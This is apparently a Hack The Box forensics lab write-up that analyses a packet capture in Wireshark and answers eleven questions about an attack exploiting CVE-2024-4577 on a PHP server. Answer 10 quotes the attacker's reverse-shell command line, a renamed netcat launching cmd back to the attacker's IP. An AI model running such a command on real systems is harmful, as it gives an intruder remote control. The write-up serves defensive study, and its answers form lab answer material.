---
tags: [ctf, htb, forensics, wireshark, pcap]
date: 2026-04-26
type: lab
platform: HTB
difficulty: easy
---

**Tool used:** Wireshark

---

1. What is the source IP address of the attacker involved in this Attack? Ans: `192.168.170.128`

First, checking the highest packets processed would make you likely believe that the attacker is `192.168.170.130`. In fact, this is the target server.

Upon checking HTTP requests, `192.168.170.128` is uploading `nc64.exe` to the server — confirming it as the attacker (not `192.168.170.130`, the server).

2. How many open ports did the attacker discover on the victim's system? Ans: 8
Use filter `(ip.addr == 192.168.170.128) && (tcp.flags.syn == 1 && tcp.flags.ack == 1)` to isolate successful SYN-ACK responses. There are 8 before the attacker focuses on port 80.

3. What is the first open port that responded on the victim's system during reconnaissance? Ans: 22

4. What is the CVE identifier for the vulnerability exploited by the attacker? Ans: CVE-2024-4577
5. What is the name and version of the vulnerable product exploited to get RCE? Ans: PHP 8.1.25

The version is visible in the HTTP stream between attacker and server. CVE-2024-4577 is a PHP CGI argument injection vulnerability.


6. What is the username of the victim account? Ans: cristo
We can further examine the HTTP streams for communication between the attacker and the server
7. At what timestamp did the attacker execute the command to gain their initial foothold on the victim system? Ans: 2025-01-22 09:47:32

The attacker gained initial foothold once they are able to spawn shell into the server.

8. What is the MITRE ATT&CK technique ID used by the attacker to gain an initial foothold? Ans: T1190

T1190 is "Exploit Public-Facing Application" in the MITRE ATT&CK Initial Access tactic.

9. What is the name of the malicious executable the attacker downloaded and executed in memory to facilitate privilege escalation on the endpoint? Ans: GodPotato-NET4.exe
10. What is the command line used by the attacker while performing privilege escalation? Ans: ./TimeProvider.exe -cmd "time.exe 192.168.170.128 5555 -e cmd"

11. The attacker failed to escalate privileges and was given an error. What is the error? Ans: Cannot create process Win32Error:2


# Key Takeaways
- Look for out-of-the-ordinary traffic by checking Statistics and top conversation to find possible attacker
- Learn to use Conversation tab to follow conversation instead of just looking around the packet and right-clicking to follow the HTTP stream
	- Filter the ip addresses of attacker and victim, then proceed to conversation tab to follow.
- Filter out successful nmap SYN-ACK handshake to see open TCP ports seen by NMAP